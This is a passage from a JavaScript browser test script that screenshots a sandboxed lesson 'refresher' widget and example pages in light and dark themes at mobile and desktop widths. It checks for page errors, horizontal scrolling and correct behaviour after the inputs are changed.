  expect('a shown answer is dashed', (await fr.locator('.k-answer').getAttribute('data-state')) === 'shown');
  expect('no page errors in the refresher frames', !app.errors.length, app.errors);
  await app.close();
  for (const theme of ['light', 'dark']) {
    const a2 = await openApp({ width: 360, height: 780, file: PAGE });
    await a2.page.goto(a2.url('#/'));
    await a2.page.evaluate(async ([h, k, l, t]) => {
      await U.rt.ready;
      document.documentElement.dataset.muTheme = t;
      document.getElementById('app').style.display = 'none';
      document.body.style.background = 'var(--bg)';
      const box = document.body.appendChild(document.createElement('div'));
      box.style.cssText = 'max-width:720px;margin:16px auto;padding:0 16px';
      window.rm = U.sandbox.mount(box, { html: h, kase: k, lesson: l });
      await window.rm.ready;
    }, [rbody, kase, parts, theme]);
    for (const step of [0, 2]) {
      await a2.page.evaluate((s) => window.rm.set('step', s), step);
      await a2.page.waitForTimeout(300);
      await a2.page.screenshot({ path: join(SHOTS, `refresher-s${step}-360-${theme}.png`), fullPage: true });
    }
    const scroll = await a2.page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth);
    expect(`refresher screenshots 360 ${theme}: no sideways scroll, no page errors`, scroll && !a2.errors.length, a2.errors);
    await a2.close();
  }
}

section('screenshots (review them in tests/out/kit/)');
for (const ex of examples) {
  for (const width of [360, 1280]) {
    for (const theme of ['light', 'dark']) {
      const app = await openApp({ width, height: 900, file: PAGE });
      await app.page.goto(app.url('#/'));
      await app.page.evaluate((t) => { document.documentElement.dataset.muTheme = t; }, theme);
      const checks = await app.page.evaluate(async (html) => {
        await U.rt.ready;
        document.getElementById('app').style.display = 'none';
        document.body.style.background = 'var(--bg)';
        const box = document.createElement('div');
        box.style.cssText = 'max-width:720px;margin:16px auto;padding:0 16px';
        document.body.appendChild(box);
        const m = window.__shot = U.sandbox.mount(box, { html, title: 'exemplar' });
        const c = await Promise.race([m.ready, new Promise((r) => setTimeout(r, 6000))]);
        await new Promise((r) => setTimeout(r, 500));
        return c;
      }, ex.body);
      const path = join(SHOTS, `${ex.name}-${width}-${theme}.png`);
      await app.page.screenshot({ path, fullPage: true });
      const scroll = await app.page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth);
      expect(`${ex.name} ${width} ${theme}: mounted, checks pass, no page errors, no sideways scroll`, Array.isArray(checks) && checks.every((c) => c.ok) && !app.errors.length && scroll, app.errors);
      // The moved state, as render.mjs captures it: every control set elsewhere, the first action pressed.
      const moved = await app.page.evaluate(async (mv) => {
        const movedValue = new Function('return ' + mv)();
        const m = window.__shot, info = await m.inputs();
        for (const c of info.inputs) await m.set(c.id, movedValue(c));
        if (info.actions.length) await m.press();
        await new Promise((r) => setTimeout(r, info.actions.length ? 1200 : 400));
        return (await m.get()).params;
      }, movedValue.toString());
      await app.page.screenshot({ path: join(SHOTS, `${ex.name}-${width}-${theme}-moved.png`), fullPage: true });
      expect(`${ex.name} ${width} ${theme}: moved state (${JSON.stringify(moved)}) without page errors`, !app.errors.length, app.errors);
      await app.close();
    }
  }
}

console.log(`\n${passed} passed, ${failures.length} failed`);
if (failures.length) { console.log(failures.map((f) => ' - ' + f).join('\n')); process.exit(1); }
